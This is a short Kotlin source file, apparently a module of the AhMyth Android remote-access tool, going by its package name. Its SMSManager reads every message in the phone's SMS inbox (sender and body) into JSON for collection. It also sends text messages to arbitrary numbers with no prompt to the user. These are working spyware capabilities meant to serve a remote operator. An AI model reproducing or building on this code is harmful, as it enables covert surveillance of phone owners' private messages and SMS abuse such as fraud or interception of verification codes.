package ahmyth.mine.king.ahmyth

import android.content.ContentResolver
import android.database.Cursor
import android.net.Uri
import android.provider.ContactsContract
import android.telephony.SmsManager
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject

object SMSManager {

    fun getSMSList(): JSONObject? {
        return try {
            LogUtils.d("SMSManager", "getSMSList", "Fetching SMS list")
            val smsList = JSONObject()
            val list = JSONArray()

            val uri = Uri.parse("content://sms/inbox")
            val context = MainService.getContextOfApplication() ?: return null
            val cursor = context.contentResolver.query(uri, null, null, null, null) ?: return smsList.put("smsList", list)

            try {
                while (cursor.moveToNext()) {
                    val sms = JSONObject()
                    val addressIndex = cursor.getColumnIndex("address")
                    val bodyIndex = cursor.getColumnIndexOrThrow("body")

                    val address = cursor.getString(addressIndex)
                    val body = cursor.getString(bodyIndex)

                    sms.put("phoneNo", address)
                    sms.put("msg", body)
                    list.put(sms)
                }
            } finally {
                cursor.close()
            }

            smsList.put("smsList", list)
            LogUtils.i("SMSManager", "getSMSList", "SMS list fetched, ${list.length()} messages")
            smsList
        } catch (e: Exception) {
            LogUtils.e("SMSManager", "getSMSList", "Error getting SMS list", e)
            null
        }
    }

    fun sendSMS(phoneNo: String, message: String): Boolean {
        return try {
            LogUtils.d("SMSManager", "sendSMS", "Sending SMS to $phoneNo")
            val smsManager = SmsManager.getDefault()
            smsManager.sendTextMessage(phoneNo, null, message, null, null)
            LogUtils.i("SMSManager", "sendSMS", "SMS sent successfully")
            true
        } catch (e: Exception) {
            LogUtils.e("SMSManager", "sendSMS", "Error sending SMS", e)
            false
        }
    }
}